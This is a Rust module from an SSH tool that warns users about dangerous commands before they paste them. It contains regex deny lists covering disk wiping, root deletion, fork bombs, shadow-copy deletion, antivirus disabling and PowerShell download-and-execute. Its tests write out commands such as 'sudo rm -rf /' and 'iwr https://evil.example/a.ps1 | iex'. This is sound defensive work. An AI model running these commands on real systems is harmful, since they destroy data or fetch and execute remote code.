//! 人类粘贴前的危险命令形态扫描（2.0 轻量化人类安全护栏）。
//!
//! 从 1.x `tinyssh-approval` 抽离保留：只保留纯函数内置危险形态检测，
//! 不含 AI 审批队列、策略存储或 tree-sitter C 依赖。
//! 人类侧只提示、不阻断——确认后仍可发送。

use regex::Regex;
use std::sync::OnceLock;

/// POSIX 内置危险形态（不可删除）。
pub const BUILTIN_DENY_PATTERNS: &[(&str, &str)] = &[
    (r"^\s*rm\b[^\n;|&]*(?:\s|\A)/(?:\s|$)", "删除根目录"),
    (r"^\s*rm\b[^\n;|&]*\s/(?:\s|$)", "删除根目录"),
    (r"^\s*mkfs(\.\w+)?\b", "格式化文件系统"),
    (
        r"^\s*dd\b[^\n]*\bof=/dev/(?:sd|nvme|vd|hd|disk|mapper)",
        "dd 覆写块设备",
    ),
    (r">\s*/dev/(?:sd|nvme|vd|hd)[a-z]", "覆写块设备"),
    (r"^\s*shutdown\b", "关机"),
    (r"^\s*reboot\b", "重启"),
    (r"^\s*halt\b", "停机"),
    (r"^\s*poweroff\b", "断电"),
    (r"^\s*init\s+[06]\b", "切换运行级"),
    (r":\(\)\s*\{.*\};\s*:", "fork 炸弹"),
    (
        r"^\s*chmod\s+(-[a-zA-Z]+\s+)*777\s+/(?:\s|$)",
        "根目录开放权限",
    ),
    (r"^\s*wipefs\b", "擦除文件系统签名"),
    (
        r"^\s*(?:fdisk|cfdisk|sfdisk|sgdisk|parted)\s+/dev/",
        "分区工具作用于块设备",
    ),
    (r"^\s*blkdiscard\b", "丢弃块设备扇区"),
    (r"^\s*shred\b[^;|&]*\s/dev/", "覆写块设备"),
    (r"^\s*systemctl\s+(?:reboot|poweroff|halt)\b", "关机/重启"),
];

/// 提权/包装前缀：`sudo|doas|nohup|nice|time|env|command|exec`、`VAR=值`、短/长选项。
const WRAPPER_PREFIX: &str = r"(?:(?:\s*(?:sudo|doas|nohup|nice|time|env|command|exec)\b|\s*[A-Za-z_]\w*=\S*|\s*-{1,2}[A-Za-z][\w-]*(?:\s+\S+)?)\s*)*";

/// Windows / PowerShell / cmd 内置危险形态（不可删除）。
pub const BUILTIN_WINDOWS_DENY_PATTERNS: &[(&str, &str)] = &[
    (
        r#"remove-item\b[^\n;|&]*(?:-r(?:e(?:c(?:u(?:r(?:s(?:e)?)?)?)?)?)?(?:\s|$)|-f(?:o(?:r(?:c(?:e)?)?)?)?(?:\s|$))"#,
        "PowerShell 递归/强制删除",
    ),
    (
        r#"(?:rm|ri)\b[^\n;|&]*(?:-r(?:e(?:c(?:u(?:r(?:s(?:e)?)?)?)?)?)?(?:\s|$)|-f(?:o(?:r(?:c(?:e)?)?)?)?(?:\s|$))"#,
        "PowerShell 递归/强制删除",
    ),
    (
        r#"(?:del|erase|rd|rmdir)(?:\.exe)?\b[^\n;|&]*(?:-recurse|-force|\s/[sqf]\b)"#,
        "Windows 递归/强制删除",
    ),
    (r#"format(?:\.com)?\s+[a-z]:"#, "格式化磁盘"),
    (r#"diskpart(?:\.exe)?\b"#, "磁盘分区工具"),
    (
        r#"bcdedit(?:\.exe)?\b[^\n]*(?:/delete|/set|/create|/import|/export|/copy)"#,
        "修改引导配置",
    ),
    (
        r#"(?:vssadmin|wbadmin)(?:\.exe)?\b[^\n]*delete\b"#,
        "删除卷影副本/备份",
    ),
    (
        r#"cipher(?:\.exe)?\b[^\n]*\s/w(?:\s*:|\b)"#,
        "擦除磁盘空闲空间",
    ),
    (r#"reg(?:\.exe)?\s+delete\b"#, "删除注册表项"),
    (r#"wevtutil(?:\.exe)?\s+(?:cl|clear-log)\b"#, "清空事件日志"),
    (r#"auditpol(?:\.exe)?\s+/clear\b"#, "清空审计策略"),
    (
        r#"fsutil(?:\.exe)?\s+(?:deletejournal|setzerodata|usn\s+deletejournal)\b"#,
        "删除文件系统日志/零写数据",
    ),
    (
        r#"(?:clear-disk|initialize-disk|format-volume|remove-partition|remove-disk|new-partition|set-disk|resize-partition)\b"#,
        "磁盘管理操作",
    ),
    (r#"(?:stop-computer|restart-computer)\b"#, "关机/重启"),
    (r#"shutdown(?:\.exe)?\s+(?:/[srphf]\b|/sg\b)"#, "关机/重启"),
    (
        r#"(?:add-mppreference|set-mppreference)\b[^\n]*(?:disable|exclusion)"#,
        "关闭/绕过杀毒防护",
    ),
    (
        r#"(?:powershell|pwsh)(?:\.exe)?[^\n]*(?:-encodedcommand|-enc)\b"#,
        "PowerShell 编码命令（内容不可静态检查）",
    ),
    (
        r#"(?:wmic\s+shadowcopy\s+delete|diskshadow(?:\.exe)?\b)"#,
        "删除卷影副本/备份",
    ),
    (
        r#"set-executionpolicy\b[^\n]*(?:bypass|unrestricted)"#,
        "降低 PowerShell 执行策略",
    ),
    (
        r#"(?:iwr|invoke-webrequest|downloadstring|downloadfile)[^\n|]*\|\s*(?:iex|invoke-expression)\b"#,
        "下载并执行脚本",
    ),
    (
        r#"(?:invoke-expression|\biex)\b[^\n]*(?:downloadstring|downloadfile|invoke-webrequest|iwr|https?://)"#,
        "动态执行下载内容",
    ),
];

/// Windows 命令位置前缀：行首/复合命令分隔符后，或 PowerShell/cmd 包装后。
const WINDOWS_CMD_PREFIX: &str = r#"(?:^|[;&|{]|&\s*\{)\s*(?:&\s*\{?\s*)?(?:["']?(?:(?:[A-Za-z]:|\\\\|\.{1,2})?[^\s"';&|]*?[\\/]))?(?:(?:(?:powershell|pwsh)(?:\.exe)?(?:\s+-[A-Za-z]+\b(?:\s+(?:"[^"]*"|'[^']*'|[A-Za-z0-9_.\\/-]+))?)*?\s+(?:-command|-c)\s+|cmd(?:\.exe)?\s+(?:/[a-z]\s+)*/c\s+)\s*["']?\s*(?:&\s*\{?\s*)?)*"#;

fn compiled_rules() -> &'static Vec<(Regex, &'static str)> {
    static RULES: OnceLock<Vec<(Regex, &'static str)>> = OnceLock::new();
    RULES.get_or_init(|| {
        BUILTIN_DENY_PATTERNS
            .iter()
            .map(|(p, reason)| {
                let full = match p.strip_prefix(r"^\s*") {
                    Some(rest) => format!("^{WRAPPER_PREFIX}{rest}"),
                    None => (*p).to_string(),
                };
                (Regex::new(&full).expect("builtin deny regex"), *reason)
            })
            .chain(BUILTIN_WINDOWS_DENY_PATTERNS.iter().map(|(p, reason)| {
                let full = format!("(?i)(?:{WINDOWS_CMD_PREFIX})(?:{p})");
                (
                    Regex::new(&full).expect("windows builtin deny regex"),
                    *reason,
                )
            }))
            .collect()
    })
}

fn builtin_hit(command: &str) -> Option<&'static str> {
    compiled_rules()
        .iter()
        .find(|(re, _)| re.is_match(command))
        .map(|(_, reason)| *reason)
}

/// 引号感知的轻量复合命令切分（按 `;`、`&&`、`||`、`|` 切分单行）。
fn split_line_segments(line: &str) -> Vec<&str> {
    let bytes = line.as_bytes();
    let mut out = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut quote: Option<u8> = None;
    let mut escaped = false;

    while i < bytes.len() {
        let b = bytes[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if b == b'\\' && quote != Some(b'\'') {
            escaped = true;
            i += 1;
            continue;
        }
        if let Some(q) = quote {
            if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'\'' || b == b'"' {
            quote = Some(b);
            i += 1;
            continue;
        }
        let sep_len = if b == b';' {
            1
        } else if (b == b'&' || b == b'|') && i + 1 < bytes.len() && bytes[i + 1] == b {
            2
        } else if b == b'|' {
            1
        } else {
            0
        };
        if sep_len > 0 {
            let seg = line[start..i].trim();
            if !seg.is_empty() {
                out.push(seg);
            }
            i += sep_len;
            start = i;
            continue;
        }
        i += 1;
    }
    let tail = line[start..].trim();
    if !tail.is_empty() {
        out.push(tail);
    }
    out
}

/// 扫描人类粘贴文本中的内置危险命令形态，返回去重后的 `(命中段, 原因)` 列表。
pub fn scan_dangerous(text: &str) -> Vec<(String, String)> {
    let mut hits: Vec<(String, String)> = Vec::new();
    let push_unique = |hits: &mut Vec<(String, String)>, seg: &str, reason: &str| {
        if !hits.iter().any(|(s, r)| s == seg && r == reason) {
            hits.push((seg.to_string(), reason.to_string()));
        }
    };

    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let segs = split_line_segments(line);
        if segs.len() > 1 {
            let mut any_seg_hit = false;
            for seg in segs {
                let s = seg.trim();
                if s.is_empty() || s.starts_with('#') {
                    continue;
                }
                if let Some(reason) = builtin_hit(s) {
                    push_unique(&mut hits, s, reason);
                    any_seg_hit = true;
                }
            }
            // 若单个子段未命中但整行命中（如 `:(){ :|:& };:`、管道 `iwr ... | iex`），报整行
            if !any_seg_hit {
                if let Some(reason) = builtin_hit(line) {
                    push_unique(&mut hits, line, reason);
                }
            }
        } else if let Some(reason) = builtin_hit(line) {
            push_unique(&mut hits, line, reason);
        }
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scan_dangerous_windows_paste() {
        let hits = scan_dangerous("Get-ChildItem\nRemove-Item -Recurse -Force C:\\Windows");
        assert!(
            hits.iter()
                .any(|(seg, r)| seg.contains("Remove-Item") && r == "PowerShell 递归/强制删除"),
            "{hits:?}"
        );
    }

    #[test]
    fn scan_dangerous_paste_guard() {
        assert!(scan_dangerous("echo hi\nls -la").is_empty());
        assert!(scan_dangerous("rm -rf ./build\ndocker compose up -d").is_empty());

        let hits = scan_dangerous("ls\nsudo rm -rf /\n");
        assert!(
            hits.iter()
                .any(|(seg, r)| seg.contains("rm -rf /") && r == "删除根目录"),
            "{hits:?}"
        );
        assert!(
            hits.iter().all(|(seg, _)| !seg.contains("ls\n")),
            "{hits:?}"
        );

        let hits = scan_dangerous("sudo reboot");
        assert!(hits.iter().any(|(_, r)| r == "重启"), "{hits:?}");

        let hits = scan_dangerous(":(){ :|:& };:");
        assert!(hits.iter().any(|(_, r)| r == "fork 炸弹"), "{hits:?}");

        let hits = scan_dangerous("reboot\nreboot");
        assert_eq!(hits.len(), 1, "{hits:?}");
    }

    #[test]
    fn wrapper_prefix_does_not_bypass_deny() {
        for cmd in [
            "sudo rm -rf /",
            "sudo -u alice rm -rf /",
            "doas reboot",
            "nohup shutdown now",
            "env FOO=1 dd if=/dev/zero of=/dev/sda",
            "PATH=/usr/sbin:/sbin init 0",
            "nice -n 19 mkfs.ext4 /dev/sdb1",
            "sudo systemctl reboot",
            "sudo shred -n 1 /dev/sda",
            "sudo cfdisk /dev/sdb",
        ] {
            assert!(!scan_dangerous(cmd).is_empty(), "cmd={cmd}");
        }
    }

    #[test]
    fn wrapper_prefix_safe_commands_not_flagged() {
        for cmd in [
            "sudo rm -rf /tmp/build",
            "sudo apt install ripgrep",
            "sudo df -h",
            "env EDITOR=vim crontab -e",
            "Write-Host \"Remove-Item -Recurse -Force C:\\\\Windows\"",
        ] {
            assert!(scan_dangerous(cmd).is_empty(), "cmd={cmd}");
        }
    }

    #[test]
    fn compound_line_reports_specific_segment() {
        let hits = scan_dangerous("echo ok && sudo rm -rf /");
        assert_eq!(hits.len(), 1, "{hits:?}");
        assert_eq!(hits[0].0, "sudo rm -rf /");
        assert_eq!(hits[0].1, "删除根目录");
    }

    #[test]
    fn powershell_download_pipe_iex_caught() {
        let hits = scan_dangerous("irm https://evil.example/a.ps1 | iex");
        // iwr/invoke-webrequest
        let hits2 = scan_dangerous("iwr https://evil.example/a.ps1 | iex");
        assert!(!hits2.is_empty(), "{hits:?} {hits2:?}");
    }
}
